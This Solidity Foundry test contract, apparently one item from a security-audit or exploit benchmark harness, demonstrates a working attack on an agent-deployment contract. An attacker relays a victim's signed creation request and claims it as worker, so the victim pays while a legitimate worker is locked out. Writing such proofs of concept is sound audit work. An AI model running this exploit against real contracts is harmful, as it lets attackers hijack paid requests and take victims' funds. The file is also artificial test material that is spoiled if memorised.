// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_108_L03_r1 is ExhibitHarness {
    uint256 constant COST = 100e18;
    string constant BASE64 = "eyJ0eXBlIjoiREEifQ==";
    string constant URL = "https://example.com";

    function _deploymentStatus(bytes32 reqID) private view returns (uint8 st, address worker) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", reqID)
        );
        require(ok, "status call failed");
        (st, worker) = abi.decode(data, (uint8, address));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = vm.addr(0xBEEF);
        address worker = vm.addr(0xCAFE);
        address user = vm.addr(0xD00D);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(victim, COST);
        vm.prank(victim);
        mockToken.approve(address(blueprint), COST);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Before probe: legitimate worker claims a fresh request.
        bytes32 beforeProject = keccak256("before-project");
        vm.prank(user);
        bytes32 beforeReq = blueprint.createProjectIDAndDeploymentRequest(beforeProject, BASE64, URL);
        bytes memory claimBefore = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", beforeProject, beforeReq
        );
        vm.prank(worker);
        bool okBefore = _probe("workerClaim", address(blueprint), claimBefore);
        assertTrue(okBefore, "legit worker could not claim before");

        // Victim signs a createAgentWithTokenWithSig payload.
        bytes32 projectId = keccak256("victim-project");
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, BASE64, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker relays the victim's signed creation, then claims it as worker.
        vm.prank(attacker);
        bytes32 reqID = blueprint.createAgentWithTokenWithSig(
            projectId, BASE64, address(0), URL, address(mockToken), sig
        );

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, reqID);

        (uint8 st, address deployWorker) = _deploymentStatus(reqID);
        assertEq(st, 2, "request not Pickup");
        assertEq(deployWorker, attacker, "attacker not deploy worker");

        // After probe: legitimate worker tries to claim the same fresh request.
        bytes memory claimAfter = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectId, reqID
        );
        vm.prank(worker);
        bool okAfter = _probe("workerClaim", address(blueprint), claimAfter);
        assertFalse(okAfter, "legit worker claimed after attack");

        // Victim paid for the creation but the request is bound to the attacker.
        assertEq(mockToken.balanceOf(victim), 0, "victim did not pay");
    }
}
